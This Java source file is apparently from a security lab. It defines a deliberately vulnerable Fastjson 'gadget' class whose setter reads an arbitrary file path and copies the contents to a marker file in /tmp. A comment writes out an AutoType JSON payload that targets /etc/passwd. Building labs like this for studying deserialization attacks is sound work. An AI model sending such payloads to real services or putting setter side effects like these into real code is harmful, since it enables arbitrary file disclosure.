package lab.fastjson.vuln;

import java.io.BufferedReader;
import java.io.FileReader;
import java.io.FileWriter;
import java.io.PrintWriter;
import java.nio.charset.StandardCharsets;
import java.time.Instant;

/**
 * File 协议 RCE Gadget
 *
 * 利用 Fastjson AutoType 实例化 java.io.BufferedReader + FileReader
 * 读取任意文件内容并写入 marker 文件。
 *
 * 攻击链：
 *   {"@type":"lab.fastjson.vuln.FileReadGadget","filePath":"/etc/passwd"}
 *     → 构造 BufferedReader(FileReader(path))
 *     → 读取文件内容
 *     → 写入 /tmp/fastjson-rce-marker.txt
 */
public class FileReadGadget {
    private String filePath;

    public String getFilePath() {
        return filePath;
    }

    // Fastjson 会调用此 setter 触发文件读取
    public void setFilePath(String filePath) {
        this.filePath = filePath;
        readFile(filePath);
    }

    private void readFile(String path) {
        if (path == null || path.isEmpty()) {
            return;
        }
        try (BufferedReader reader = new BufferedReader(new FileReader(path))) {
            StringBuilder content = new StringBuilder();
            String line;
            while ((line = reader.readLine()) != null) {
                if (content.length() > 0) content.append("\n");
                content.append(line);
            }

            // 将读取的文件内容追加到 marker 文件
            try (PrintWriter pw = new PrintWriter(new FileWriter("/tmp/fastjson-rce-marker.txt", true))) {
                pw.println("[FILE_READ] " + path);
                pw.println(content.toString());
                pw.println("[END]");
            }
        } catch (Exception e) {
            throw new IllegalStateException("Failed to read file: " + path, e);
        }
    }

    @Override
    public String toString() {
        return "FileReadGadget{filePath='" + filePath + "'}";
    }
}
